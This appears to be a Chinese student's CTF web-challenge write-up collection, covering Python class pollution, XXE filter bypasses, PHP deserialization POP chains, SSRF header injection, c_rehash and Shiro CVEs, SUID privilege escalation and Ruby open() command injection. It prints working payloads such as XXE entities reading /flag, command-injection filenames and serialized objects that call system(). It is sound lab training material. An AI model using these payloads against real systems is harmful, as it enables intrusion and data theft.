a='";s:3:"key";s:5:"UUCTF";s:8:"basedata";s:176:"Tzo3OiJub3RoaW5nIjozOntzOjE6ImEiO047czoxOiJiIjtSOjI7czoxOiJ0IjtPOjY6Im91dHB1dCI6MTp7czoxOiJhIjtPOjc6InlvdXdhbnQiOjE6e3M6MzoiY21kIjtzOjIzOiJzeXN0ZW0oJ2NhdCBmbGFnLnBocCcpOyI7fX19";s:2:"ob";N;}"'
b=len(a)
print(b*"hacker"+a)
```

[参考](https://blog.csdn.net/qq_43431158/article/details/108210822)

## 11.DASCTF 2023 ezweb

打开给了源码

```python
import uuid

from flask import Flask, request, session
from secret import black_list
import json

app = Flask(__name__)
app.secret_key = str(uuid.uuid4())

def check(data):
    for i in black_list:
        if i in data:
            return False
    return True

def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

class user():
    def __init__(self):
        self.username = ""
        self.password = ""
        pass
    def check(self, data):
        if self.username == data['username'] and self.password == data['password']:
            return True
        return False

Users = []

@app.route('/register',methods=['POST'])
def register():
    if request.data:
        try:
            if not check(request.data):
                return "Register Failed"
            data = json.loads(request.data)
            if "username" not in data or "password" not in data:
                return "Register Failed"
            User = user()
            merge(data, User)
            Users.append(User)
        except Exception:
            return "Register Failed"
        return "Register Success"
    else:
        return "Register Failed"

@app.route('/login',methods=['POST'])
def login():
    if request.data:
        try:
            data = json.loads(request.data)
            if "username" not in data or "password" not in data:
                return "Login Failed"
            for user in Users:
                if user.check(data):
                    session["username"] = data["username"]
                    return "Login Success"
        except Exception:
            return "Login Failed"
    return "Login Failed"

@app.route('/',methods=['GET'])
def index():
    return open(__file__, "r").read()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5010)
```

提供了一个注册的路由和登录的路由

以为是session伪造

但是解码的时候没有提供密钥

看wp吧害

## python原型链污染

在 Python中，对象的属性和方法可以通过原型链继承来获取。每个对象都有一个原型，原型上定义了对象可以访问的属性和方法。当对象访问属性或方法时，会先在自身查找，如果找不到就会去原型链上的上级对象中查找，原型链污染攻击的思路是通过修改对象原型链中的属性，使得程序在访问属性或方法时得到不符合预期的结果。常见的原型链污染攻击包括修改内置对象的原型、修改全局对象的原型等
需要合并函数merge（src，dst）

```python
def merge(src, dst):  #src为原字典，dst为目标字典
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):  #键值对字典形式
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))  #递归到字典最后一层
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:  #class形式
            merge(v, getattr(dst, k))  #递归到最终的父类
        else:
            setattr(dst, k, v)
```

（这里不是很会等学了面向对象编程再说）

注意到调用了__file__类，可以调用全局变量将这个file修改为需要的/flag目录

过滤了__init__,可以使用uncode去编码绕过

```
{"username":"admin","password":"123456","\u005F\u005F\u0069\u006E\u0069\u0074\u005F\u005F":{"__globals__":{"__file__":"../../../proc/1/environ"}}}
```

发包之后再源文件就可以得到flag

后面更新会减少

开始学jvav啦

## 12[CSAWQual 2019]Unagi看xxe各种绕过

打开环境

网站给了我们一个上传文件的接口

上传简单的1.php一句话木马，显示上传不为所需的文件后缀

随便上传了一个1.1，也被过滤，看来是白名单

nikto是扫描，看到nigix的版本是1.12，查了下有没有现成的cve

有的但是用不上

看到有一个here界面，看到以下内容

```xml
<?xml version='1.0'?>
<users>
    <user>
        <username>alice</username>
        <password>passwd1</password>
        <name>Alice</name>
        <email>alice@fakesite.com</email>
        <group>CSAW2019</group>
    </user>
    <user>
        <username>bob</username>
        <password>passwd2</password>
        <name> Bob</name>
        <email>bob@fakesite.com</email>
        <group>CSAW2019</group>
    </user>
</users>
```

看来这里上传的应该是xml文件

尝试上传一个恶意的xml文件

```xml
<?xml version='1.0'?>
<!DOCTYPE users [
<!ENTITY xxe SYSTEM "file:///flag" >]>
<users>
    <user>
        <username>bob</username>
        <password>passwd2</password>
        <name> Bob</name>
        <email>bob@fakesite.com</email>
        <group>&xxe;</group>
    </user>
</users>
```

但是显示被waf掉了

这里需要绕过

## xxe的各种绕过

1.XML通常用于从movies到Docker容器的所有内容的元数据，并且是API协议(如REST、WSDL、SOAP、Web-RPC和其他协议)的基础，而且，一个应用程序可能包含多个链接的XML解释器，这些解释器处理来自不同应用程序层的数据。这种通过XML解释器在应用程序堆栈中的不同位置注入外部实体的潜在隐患使XXE变得很危险。

XXE不是一个bug，而是XML解析器的well-documented特性。XML数据格式允许您在XML文档中包含任何外部文本文件的内容。

以下为一次xxe攻击的实例

```xml
<?xml version='1.0'?>
<!DOCTYPE users [
<!ENTITY xxe SYSTEM "file:///flag" >]>
<root>&xxe</root>
```

在<?xml>里面确定文档的特征，版本和编码等

在<!DOCTYPE>里面设置外部链接

在下面的正文里面加入设置的外部链接然后输出链接对应内容

（1）开头添加额外空格

waf在检测xml文件的时候，可能只检查了xml文档的开头部分，只解析了他的开头

同时xml也允许在`<?xml?>`或`<!DOCTYPE>`中插入额外的空格

直接构造一个超级长的空格串，然后绕过waf

```
 <?xml[....1000000空格......]version='1.0'?><!DOCTYPE users [<!ENTITY xxe SYSTEM "file:///flag" >]><root>&xxe</root>
```

（2）无效的格式

有的WAF不会读取链接文件的内容，但是当链接的文件存在在声明里面，这意味着未读取文件内容的WAF将不会读取文档中实体的声明。而指向未知实体的链接又会阻止XML解析器导致错误。

（3）外来编码

这也就是此题的解法

除了前面提到的xml文档的三个部分之外，还有位于它们之上的第四个部分，它们控制文档的编码（例如xml ?）——文档的第一个字节带有可选的BOM(字节顺序标记)。

一个xml文档不仅可以用UTF-8编码，也可以用UTF-16(两个变体 - BE和LE)、UTF-32(四个变体 - BE、LE、2143、3412)和EBCDIC编码。

这里直接使用utf-16转换文档，上传之后得到flag、

（4）在一个文档中使用两种类型的编码

不同的解析器可能在不同的时间转换编码。Java解析器(javax.xml.parsers)在xml ?结束后严格地更改字符集，而libxml2解析器可以在执行“编码”属性的值之后或在处理xml ?之前或之后切换编码。

参考

[绕过WAF保护的XXE - 先知社区 (aliyun.com)]([https://xz.aliyun.com/t/4059#:~:text=libxml2的文档，在标记中间将编码从utf-16le更改为utf-16be：](https://xz.aliyun.com/t/4059#:~:text=libxml2%E7%9A%84%E6%96%87%E6%A1%A3%EF%BC%8C%E5%9C%A8%E6%A0%87%E8%AE%B0%E4%B8%AD%E9%97%B4%E5%B0%86%E7%BC%96%E7%A0%81%E4%BB%8Eutf-16le%E6%9B%B4%E6%94%B9%E4%B8%BAutf-16be%EF%BC%9A) libxml2的文档，编码从utf-8改为ebcdic-us：,正如你所看到的，有许多绕过方法。 防止XXE的最好方法是配置应用程序本身，以安全的方式初始化XML解析器。)

## 13[NCTF 2018]Easy_Audit

源码都给了，要什么飞机（还是不会做）

```php
<?php
highlight_file(__FILE__);
error_reporting(0);
if($_REQUEST){
    foreach ($_REQUEST as $key => $value) {
        if(preg_match('/[a-zA-Z]/i', $value))   die('waf..');
    }
}

if($_SERVER){
    if(preg_match('/yulige|flag|nctf/i', $_SERVER['QUERY_STRING']))  die('waf..');
}

if(isset($_GET['yulige'])){
    if(!(substr($_GET['yulige'], 32) === md5($_GET['yulige']))){//直接传入数组就可以让两边都可以变为false
        die('waf..');
    }else{
        if(preg_match('/nctfisfun$/', $_GET['nctf']) && $_GET['nctf'] !== 'nctfisfun'){//直接双写n绕过
            $getflag = file_get_contents($_GET['flag']);
        }
        if(isset($getflag) && $getflag === 'ccc_liubi'){
            include 'flag.php';
            echo $flag;
        }else die('waf..');
    }
}
?>
```

上来就有一个问题

$_REQUEST检测了所有上传的数据，一旦检测到存在字母就直接die()；

### _REQUEST变量覆盖

当超全局变量request检测的到get和post传了一个同名变量的值，post的值会默认覆盖掉get的值

在这里就可以post和get同时传值的方法来做到绕过

### $_SERVER[‘QUERY_STRING’]绕过

$_SERVER[‘QUERY_STRING’]匹配的是原始数据，也就不会经过处理，例如url编码的解码等

可以使用url编码绕过

其他都是常规的

更改文件内容直接使用data伪协议

## 14.[CISCN 2022初赛] online_crt

我这水平还是做不了这种题

上来给了源码

```python
import datetime
import json
import os
import socket
import uuid
from cryptography import x509
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import NameOID
from flask import Flask
from flask import render_template
from flask import request

app = Flask(__name__)

app.config['SECRET_KEY'] = os.urandom(16)

def get_crt(Country, Province, City, OrganizationalName, CommonName, EmailAddress):
    root_key = rsa.generate_private_key(
        public_exponent=65537,
        key_size=2048,
        backend=default_backend()
    )
    subject = issuer = x509.Name([
        x509.NameAttribute(NameOID.COUNTRY_NAME, Country),
        x509.NameAttribute(NameOID.STATE_OR_PROVINCE_NAME, Province),
        x509.NameAttribute(NameOID.LOCALITY_NAME, City),
        x509.NameAttribute(NameOID.ORGANIZATION_NAME, OrganizationalName),
        x509.NameAttribute(NameOID.COMMON_NAME, CommonName),
        x509.NameAttribute(NameOID.EMAIL_ADDRESS, EmailAddress),
    ])
    root_cert = x509.CertificateBuilder().subject_name(
        subject
    ).issuer_name(
        issuer
    ).public_key(
        root_key.public_key()
    ).serial_number(
        x509.random_serial_number()
    ).not_valid_before(
        datetime.datetime.utcnow()
    ).not_valid_after(
        datetime.datetime.utcnow() + datetime.timedelta(days=3650)
    ).sign(root_key, hashes.SHA256(), default_backend())
    crt_name = "static/crt/" + str(uuid.uuid4()) + ".crt"
    with open(crt_name, "wb") as f:
        f.write(root_cert.public_bytes(serialization.Encoding.PEM))
    return crt_name
@app.route('/', methods=['GET', 'POST'])
def index():
    return render_template("index.html")
@app.route('/getcrt', methods=['GET', 'POST'])
def upload():
    Country = request.form.get("Country", "CN")
    Province = request.form.get("Province", "a")
    City = request.form.get("City", "a")
    OrganizationalName = request.form.get("OrganizationalName", "a")
    CommonName = request.form.get("CommonName", "a")
    EmailAddress = request.form.get("EmailAddress", "a")
    return get_crt(Country, Province, City, OrganizationalName, CommonName, EmailAddress)
@app.route('/createlink', methods=['GET'])
def info():
    json_data = {"info": os.popen("c_rehash static/crt/ && ls static/crt/").read()}
    return json.dumps(json_data)
@app.route('/proxy', methods=['GET'])
def proxy():
    uri = request.form.get("uri", "/")
    client = socket.socket()
    client.connect(('localhost', 8887))
    msg = f'''GET {uri}
    HTTP/1.1
Host: test_api_host
User-Agent: Guest
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
'''
    client.send(msg.encode())
    data = client.recv(2048)
    client.close()
    return data.decode()
app.run(host="0.0.0.0", port=8888)
```

```go
package main

import (
	"github.com/gin-gonic/gin"
	"os"
	"strings"
)

func admin(c *gin.Context) {
	staticPath := "/app/static/crt/"
	oldname := c.DefaultQuery("oldname", "")
	newname := c.DefaultQuery("newname", "")
	if oldname == "" || newname == "" || strings.Contains(oldname, "..") || strings.Contains(newname, "..") {
		c.String(500, "error")
		return
	}
	if c.Request.URL.RawPath != "" && c.Request.Host == "admin" {
		err := os.Rename(staticPath+oldname, staticPath+newname)
		if err != nil {
			return
		}
		c.String(200, newname)
		return
	}
	c.String(200, "no")
}

func index(c *gin.Context) {
	c.String(200, "hello world")
}

func main() {
	router := gin.Default()
	router.GET("/", index)
	router.GET("/admin/rename", admin)

	if err := router.Run(":8887"); err != nil {
		panic(err)
	}
}
```

```perl
my $dir = "/usr/lib/ssl";
my $prefix = "/usr";
my $errorcount = 0;
my $openssl = $ENV{OPENSSL} || "openssl";
my $pwd;
my $verbose = 0;
my $symlink_exists=eval {symlink("",""); 1};
my $removelinks = 1;
##  Parse flags.
while ( $ARGV[0] =~ /^-/ ) {
    my $flag = shift @ARGV;
    last if ( $flag eq '--');
    if ( $flag eq '-h' || $flag eq '-help' ) {
	    help();
    } elsif ( $flag eq '-n'){
		$removelinks = 0;
    } elsif ( $flag eq '-v' ) {
	    $verbose++;
    }
    else {
	    print STDERR "Usage error; try -h.\n";
	    exit 1;
    }
}

sub help {
	print "Usage: c_rehash [-old] [-h] [-help] [-v] [dirs...]\n";
	print "   -old use old-style digest\n";
	print "   -h or -help print this help text\n";
	print "   -v print files removed and linked\n";
	exit 0;
}

eval "require Cwd";
if (defined(&Cwd::getcwd)) {
	$pwd=Cwd::getcwd();
} else {
	$pwd=`pwd`;
	chomp($pwd);
}

# DOS/Win32 or Unix delimiter?  Prefix our installdir, then search.
my $path_delim = ($pwd =~ /^[a-z]\:/i) ? ';' : ':';
$ENV{PATH} = "$prefix/bin" . ($ENV{PATH} ? $path_delim . ${PATH} : "");

if (! -x $openssl) {
	my $found = 0;
	foreach (split /$path_delim/, $ENV{PATH}) {
		if (-x "$_/$openssl")
		{
			$found = 1;
			$openssl = "$_/$openssl";
			last;
		}
	}
	if ($found == 0) {
		print STDERR "c_rehash: rehashing skipped ('openssl' program not available)\n";
		exit 0;
	}
}

if (@ARGV) {
	@dirlist = @ARGV;
} elsif ($ENV{SSL_CERT_DIR}) {
	@dirlist = split /$path_delim/, $ENV{SSL_CERT_DIR};
} else {
	$dirlist[0] = "$dir/certs";
}

if (-d $dirlist[0]) {
	chdir $dirlist[0];
	$openssl="$pwd/$openssl" if (!-x $openssl);
	chdir $pwd;
}

foreach (@dirlist) {
	if (-d $_ ) {
            if ( -w $_) {
		hash_dir($_);
            } else {
                print "Skipping $_, can't write\n";
                $errorcount++;
            }
	}
}
exit($errorcount);

sub hash_dir {
	my %hashlist;
	print "Doing $_[0]\n";
	chdir $_[0];
	opendir(DIR, ".");
	my @flist = sort readdir(DIR);
	closedir DIR;
	if ( $removelinks ) {
		# Delete any existing symbolic links
		foreach (grep {/^[\da-f]+\.r{0,1}\d+$/} @flist) {
			if (-l $_) {
				print "unlink $_" if $verbose;
				unlink $_ || warn "Can't unlink $_, $!\n";
			}
		}
	}
	FILE: foreach $fname (grep {/\.(pem)|(crt)|(cer)|(crl)$/} @flist) {
		# Check to see if certificates and/or CRLs present.
		my ($cert, $crl) = check_file($fname);
		if (!$cert && !$crl) {
			print STDERR "WARNING: $fname does not contain a certificate or CRL: skipping\n";
			next;
		}
		link_hash_cert($fname) if ($cert);
		link_hash_cert_old($fname) if ($cert);
		link_hash_crl($fname) if ($crl);
		link_hash_crl_old($fname) if ($crl);
	}
}

sub check_file {
	my ($is_cert, $is_crl) = (0,0);
	my $fname = $_[0];
	open IN, $fname;
	while(<IN>) {
		if (/^-----BEGIN (.*)-----/) {
			my $hdr = $1;
			if ($hdr =~ /^(X509 |TRUSTED |)CERTIFICATE$/) {
				$is_cert = 1;
				last if ($is_crl);
			} elsif ($hdr eq "X509 CRL") {
				$is_crl = 1;
				last if ($is_cert);
			}
		}
	}
	close IN;
	return ($is_cert, $is_crl);
}
sub link_hash_cert {
		my $fname = $_[0];
		my $x509hash = $_[1] || '-subject_hash';
		$fname =~ s/'/'\\''/g;
		my ($hash, $fprint) = `"$openssl" x509 $x509hash -fingerprint -noout -in "$fname"`;
		chomp $hash;
		chomp $fprint;
		$fprint =~ s/^.*=//;
		$fprint =~ tr/://d;
		my $suffix = 0;
		# Search for an unused hash filename
		while(exists $hashlist{"$hash.$suffix"}) {
			# Hash matches: if fingerprint matches its a duplicate cert
			if ($hashlist{"$hash.$suffix"} eq $fprint) {
				print STDERR "WARNING: Skipping duplicate certificate $fname\n";
				return;
			}
			$suffix++;
		}
		$hash .= ".$suffix";
		if ($symlink_exists) {
			print "link $fname -> $hash\n" if $verbose;
			symlink $fname, $hash || warn "Can't symlink, $!";
		} else {
			print "copy $fname -> $hash\n" if $verbose;
                        if (open($in, "<", $fname)) {
                            if (open($out,">", $hash)) {
                                print $out $_ while (<$in>);
                                close $out;
                            } else {
                                warn "can't open $hash for write, $!";
                            }
                            close $in;
                        } else {
                            warn "can't open $fname for read, $!";
                        }
		}
		$hashlist{$hash} = $fprint;
}

sub link_hash_cert_old {
		link_hash_cert($_[0], '-subject_hash_old');
}

sub link_hash_crl_old {
		link_hash_crl($_[0], '-hash_old');
}

# Same as above except for a CRL. CRL links are of the form <hash>.r<n>

sub link_hash_crl {
		my $fname = $_[0];
		my $crlhash = $_[1] || "-hash";
		$fname =~ s/'/'\\''/g;
		my ($hash, $fprint) = `"$openssl" crl $crlhash -fingerprint -noout -in '$fname'`;
		chomp $hash;
		chomp $fprint;
		$fprint =~ s/^.*=//;
		$fprint =~ tr/://d;
		my $suffix = 0;
		# Search for an unused hash filename
		while(exists $hashlist{"$hash.r$suffix"}) {
			# Hash matches: if fingerprint matches its a duplicate cert
			if ($hashlist{"$hash.r$suffix"} eq $fprint) {
				print STDERR "WARNING: Skipping duplicate CRL $fname\n";
				return;
			}
			$suffix++;
		}
		$hash .= ".r$suffix";
		if ($symlink_exists) {
			print "link $fname -> $hash\n" if $verbose;
			symlink $fname, $hash || warn "Can't symlink, $!";
		} else {
			print "cp $fname -> $hash\n" if $verbose;
			system ("cp", $fname, $hash);
                        warn "Can't copy, $!" if ($? >> 8) != 0;
		}
		$hashlist{$hash} = $fprint;
}
```

（什么jb语言没见过相似）

照着wp慢慢来源码分析

python的是外网的源码，在/的路由可以传入一系列数据

然后在/getcrt得到crt的证书地址

在/proxy路由里面可以得到访问结果

然后在/createlink建立链接

内网是一个go语言书写的框架，对外网/proxy访问有反应

可以使用/admin/rename路由去修改名字

注意到在python的/proxy

像内网发包的时候只是进行了url的简单拼接，并没有实际的检验

```
  msg = f'''GET {uri}
    HTTP/1.1
Host: test_api_host
User-Agent: Guest
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
'''
```

在这里可以构造问题语句

直接构造url=/admin/rename去访问后端路由

go后端只是简单的检验了

```go
if c.Request.URL.RawPath != "" && c.Request.Host == "admin" {
		err := os.Rename(staticPath+oldname, staticPath+newname)
		if err != nil {
			return
		}
```

路径是否为空和host是否为admin

### url注入http头

```
Request.Host为请求的host头，在python中请求包中host头是固定的(test_host_api)，这里我们需要想办法让go后端认为host值为admin

python在代理请求时直接使用了socket发送raw数据包，在数据包{uri}处没有过滤，所以我们可以在uri注入一个host头来替换原本的头
GET / HTTP /1.1
Host: admin
User-Agent: Guest
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close

HTTP /1.1
Host: test_api_host
User-Agent: Guest
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
```

### go的RawPath特性

Request.URL.RawPath检验，有一个特性

go语言中会对原始url进行解码(反转义)，如果解码后再编码的url和原始url不同，那么RawPath会被设置为原始url，反之会被设置为空

将一个被url编码的/转换为原始的，就可以避免被制空

### c_rehash命令执行 C VE-2022-1292

在生成软连接的时候，文件的名字拼接过程没有过滤反引号`,存在rce的可能

构造

恶意的文件名字，拼接到文件中去，实现rce

## 15.[nepctf2023]ez_java_checkin

提示是一个很老的cve

抓包看到cookie有一个remerner，name什么的cookies很奇怪

上网查询

### CVE-2016-4437

一把梭

写一个内存马

![123](C:\Users\lenovo\Desktop\life\学习wp\123.png)

然后sudo提权

![12323](C:\Users\lenovo\Desktop\life\学习wp\12323.png)

## 16.[nepctf2023]独步天下-转生成为镜花水月中的王者

第一次渗透

上来whoami测试了下结果是pwn

几乎没啥权限

```
total 8 drwxr-xr-x 2 0 0 0 Jul 17 09:46 bin drwxr-xr-x 7 0 0 2260 Aug 12 06:29 dev drwxr-xr-x 2 0 0 0 Jul 17 09:46 etc -rwxr----- 1 0 0 72 Jul 17 09:46 flag drwxr-xr-x 3 0 0 0 Jul 17 09:46 home -rwxr-xr-x 1 0 0 423 Jul 17 09:58 init drwxr-xr-x 3 0 0 0 Jul 17 09:46 lib drwxr-xr-x 2 0 0 0 Jul 17 09:46 lib64 lrwxrwxrwx 1 0 0 11 Jul 17 09:46 linuxrc -> bin/busybox dr-xr-xr-x 99 0 0 0 Aug 12 06:29 proc drwx------ 2 0 0 0 Jun 9 14:24 root drwxr-xr-x 2 0 0 0 Jul 17 09:46 sbin dr-xr-xr-x 12 0 0 0 Aug 12 06:29 sys drwxrwxrwt 2 0 0 40 Aug 12 06:29 tmp drwxr-xr-x 4 0 0 0 Jul 17 09:46 usr
```

看了下都没权限

尝试使用suid提权，发现一个nmap有权限进行调用

上nmap 去尝试建立一个交互式反应

```
nmap --interactive
```

然而发现跳出来一个

ports-alive不存在

这里需要用点活

### 环境注入

在这里namp调用的时候 ports-alive不存在

我们可以在环境变量里面添加上/tmp目录，

同时在tmp目录下创建一个恶意的 ports-alive文件

root会调用这个恶意的文件

从而完成注入

![312](C:\Users\lenovo\Desktop\life\学习wp\312.png)

比赛虽然环境有点草台班子

但是

题目质量很高

## 17.[NCTF 2018]全球最大交友网站

是一个git泄露回滚

使用一个超级好用的脚本

scrabble <http://node4.anna.nssctf.cn:28343/>

把git给拿下来然后在本地git仓库回滚

```
git log //显示修改历史
git show head +名字//展示修改记录得到flag
```

## 18.[安洵杯 2019]easy_web

img存在任意文件读取，直接读取index.php

编码方式是hex加密后两次base64加密

读取到index。php

```php
<?php
error_reporting(E_ALL || ~ E_NOTICE);
header('content-type:text/html;charset=utf-8');
$cmd = $_GET['cmd'];
if (!isset($_GET['img']) || !isset($_GET['cmd']))
    header('Refresh:0;url=./index.php?img=TXpVek5UTTFNbVUzTURabE5qYz0&cmd=');
$file = hex2bin(base64_decode(base64_decode($_GET['img'])));

$file = preg_replace("/[^a-zA-Z0-9.]+/", "", $file);
if (preg_match("/flag/i", $file)) {
    echo '<img src ="./ctf3.jpeg">';
    die("xixiï½ no flag");
} else {
    $txt = base64_encode(file_get_contents($file));
    echo "<img src='data:image/gif;base64," . $txt . "'></img>";
    echo "<br>";
}
echo $cmd;
echo "<br>";
if (preg_match("/ls|bash|tac|nl|more|less|head|wget|tail|vi|cat|od|grep|sed|bzmore|bzless|pcre|paste|diff|file|echo|sh|\'|\"|\`|;|,|\*|\?|\\|\\\\|\n|\t|\r|\xA0|\{|\}|\(|\)|\&[^\d]|@|\||\\$|\[|\]|{|}|\(|\)|-|<|>/i", $cmd)) {
    echo("forbid ~");
    echo "<br>";
} else {
    if ((string)$_POST['a'] !== (string)$_POST['b'] && md5($_POST['a']) === md5($_POST['b'])) {
        echo ` `;//输出运行结果
    } else {
        echo ("md5 is funny ~");
    }
}

?>
<html>
<style>
  body{
   background:url(./bj.png)  no-repeat center center;
   background-size:cover;
   background-attachment:fixed;
   background-color:#CCCCCC;
}
</style>
<body>
</body>
</html>
```

简单的md5强碰撞

```
a=M%C9h%FF%0E%E3%5C%20%95r%D4w%7Br%15%87%D3o%A7%B2%1B%DCV%B7J%3D%C0x%3E%7B%95%18%AF%BF%A2%00%A8%28K%F3n%8EKU%B3_Bu%93%D8Igm%A0%D1U%5D%83%60%FB_%07%FE%A2&
b=M%C9h%FF%0E%E3%5C%20%95r%D4w%7Br%15%87%D3o%A7%B2%1B%DCV%B7J%3D%C0x%3E%7B%95%18%AF%BF%A2%02%A8%28K%F3n%8EKU%B3_Bu%93%D8Igm%A0%D1%D5%5D%83%60%FB_%07%FE%A2
```

过滤了一堆。。。没过滤反斜杠\

直接l\s ca\t /flag

直接得到flag

注意cat+flag，因为没有+号的话也会被解析成路径

在这里也可以使用sort /flag

## 19.[第五空间]2023 png图片转换器

上来给了源码

```ruby
require 'sinatra'
require 'digest'
require 'base64'

get '/' do
  open("./view/index.html", 'r').read()
end

get '/upload' do
  open("./view/upload.html", 'r').read()
end

post '/upload' do
  unless params[:file] && params[:file][:tempfile] && params[:file][:filename] && params[:file][:filename].split('.')[-1] == 'png'
    return "<script>alert('error');location.href='/upload';</script>"
  end
  begin
    filename = Digest::MD5.hexdigest(Time.now.to_i.to_s + params[:file][:filename]) + '.png'
    open(filename, 'wb') { |f|
      f.write open(params[:file][:tempfile],'r').read()
    }
    "Upload success, file stored at #{filename}"
  rescue
    'something wrong'
  end

end

get '/convert' do
  open("./view/convert.html", 'r').read()
end

post '/convert' do
  begin
    unless params['file']
      return "<script>alert('error');location.href='/convert';</script>"
    end

    file = params['file']
    unless file.index('..') == nil && file.index('/') == nil && file =~ /^(.+)\.png$/
      return "<script>alert('dont hack me');</script>"
    end
    res = open(file, 'r').read()
    headers 'Content-Type' => "text/html; charset=utf-8"
    "var img = document.createElement(\"img\");\nimg.src= \"data:image/png;base64," + Base64.encode64(res).gsub(/\s*/, '') + "\";\n"
  rescue
    'something wrong'
  end
end
```

网站提供了两个路由，一个是上传，一个是浏览

然而上传的是地方已经处理的名字和文件的后缀是png，没办法上传🐎

同时在读取文件的地方存在的任意文件读取的问题由于过滤了../难以做到目录穿越

这里存在rce的问题

### ruby file.open漏洞

在尝试打开一个文件的时候，是可以接受管道符的

在这里使用管道符去进行链接，使用``去作为执行

### 在linux里面``的作用

凡是打上反引号的命令，首先将反引号内的命令执行一次，然后再将已经执行过的命令得到的结果再执行一次，就可以得到我们反引号的输出

这里可以使用echo讲所得的内容输出到目标的png里面，用管道符号去链接

```
| `echo ZW52IA== |base64 -d` > 7fd42952478a381f318b19cf148f48c0.png
```

然后得到flag

## 20.pop子和pipi美

```php
<?php
error_reporting(0);
//flag is in f14g.php
class Popuko {
    private $No_893;
    public function POP_TEAM_EPIC(){
        $WEBSITE  = "MANGA LIFE WIN";
    }
    public function __invoke(){
        $this->append($this->No_893);
    }
    public function append($anti_takeshobo){
        include($anti_takeshobo);
    }
}
class Pipimi{
    public $pipi;
    public function PIPIPMI(){
        $h = "超喜欢POP子ww,你也一样对吧(举刀)";
    }
    public function __construct(){
        echo "Pipi美永远不会生气ww";
        $this->pipi = array();
    }
    public function __get($corepop){
        $function = $this->p;
        return $function();
    }
}
class Goodsisters{

    public function PopukoPipimi(){
        $is = "Good sisters";
    }

    public $kiminonawa,$str;

    public function __construct($file='index.php'){
        $this->kiminonawa = $file;
        echo 'Welcome to HNCTF2022 ,';
        echo 'This is '.$this->kiminonawa."<br>";
    }
    public function __toString(){
        return $this->str->kiminonawa;
    }

    public function __wakeup(){
        if(preg_match("/popzi|flag|cha|https|http|file|dict|ftp|pipimei|gopher|\.\./i", $this->kiminonawa)) {
            echo "仲良ピース!";
            $this->kiminonawa = "index.php";
        }
    }
}
if(isset($_GET['pop'])) @unserialize($_GET['pop']);

else{
    $a=new Goodsisters;
    if(isset($_GET['pop_EP']) && $_GET['pop_EP'] == "ep683045"){
        highlight_file(__FILE__);
        echo '欸嘿,你也喜欢pop子~对吧ww';
    }
}
```

攻击点在popuko类的append函数的地方存在文件包含

链子的结尾

然后链子的开头，位于Goodsisters类的wakeup，这里

```php
$this->kiminonawa = "index.php";
```

触发tostring，然后只要str类里面没有kiminonawa成员就会触发get（）

### 序列化可以序列化不存在的成员

直接构造一个p，序列化

于是完成了构造

下面是payload

```php
<?php
class Popuko {
    private $No_893="php://filter/read=convert.base64-encode/resource=f14g.php";
}

class Pipimi{
    public $pipi;
}

 class Goodsisters{
        public $kiminonawa;
        public $str;
    }
    $pop=new Goodsisters;
    $pop->str=new Pipimi;
    $pop->str->p=new Popuko;
$hello=new Goodsisters;
$hello->kiminonawa=$pop;

echo urlencode(serialize($pop));
?>
```

如果不ur编码，一部分内容会无法传上去

## 21.蓝帽杯2023初赛 funny_php

这初赛的水平真的蛮高的，几十行的代码牛魔硬生生看了好久

*真的答辩*

上源码

```php
<?php
class Saferman{
    public $check = True;
    public function __destruct(){
        if($this->check === True){
            file($_GET['secret']);
        }
    }
    public function __wakeup(){
        $this->check=False;
    }
}
if(isset($_GET['my_secret.flag'])){
    unserialize($_GET['my_secret.flag']);
}else{
    highlight_file(__FILE__);
}
```

起手先whatweb扫一下 php版本7.4.33（记住这个，后面要考）

如果直接传值传入my_secret.flag，会被php处理掉，

### php对非法变量名字的处理

> 变量中的变量名，其中的点和下划线会被转换成下划线

这里需要一个tips

```
当PHP版本小于8时，如果参数中出现中括号[，中括号会被转换成下划线_，但是会出现转换错误导致接下来如果该参数名中还有非法字符并不会继续转换成下划线_，也就是说如果中括号[出现在前面，那么中括号[还是会被转换成下划线_，但是因为出错导致接下来的非法字符并不会被转换成下划线_
```

这里传值传入my]secret.flag

然后就是基本的反序列化，这里需要绕过wakeup方法

### 绕过wakeup方法总结

#### 1.cve-2016-7124

> 这里对版本有要求
>
> PHP5:<5.6.25 PHP7:<7.0.10

对象的属性数量大于真实值，这里用不了

#### 2.php issue#9618v

[php issue#9618](https://github.com/php/php-src/issues/9618)提到了最新版wakeup()的一种bug，可以通过在反序列化后的字符串中包含字符串长度错误的变量名使反序列化在__wakeup之前调用__destruct()函数，最后绕过__wakeup()，

> 版本
>
> - 7.4.x -7.4.30
> - 8.0.x

在以下情况下也会触发此事件。

- ```
  - 删除)。
  - 类属性的数量不一致。
  - 属性键的长度不匹配。
  - 属性值的长度不匹配。
  - 删除；

  #### 3.fast_destruct

  > 有点类似于强制gc
  ```

删除最后的大括号
数组对象占用指针（改数字)
//a:2:{i:0;O:1:”a”:1:{s:1:”a”;s:3:”123”;}i:1;s:4:”1234”;} 这是正常的
//a:2:{i:0;O:1:”a”:1:{s:1:”a”;s:3:”123”;}i:0;s:4:”1234”;} payload
//a:2:{i:0;O:1:”a”:1:{s:1:”a”;s:3:”123”;}i:1;s:4:”1234”; payload

````
利用方式就是 a=null是直接将a 指向的数据结构置空，同时将其引用计数归0。

data=O:1:"A":2:{s:4:"info";O:1:"B":1:{s:3:"end";N;}s:3:"end";s:2:"1";}
所以类似于这样写，他会产生垃圾，然后被GC回收，引发fast-destruct

##### 属性值的长度不匹配

data=O:1:"A":2:{s:4:"info";O:1:"B":1:{s:3:"end";N;}s:3:"end";s:1:"12";}
很可能也只是GC回收的衍生

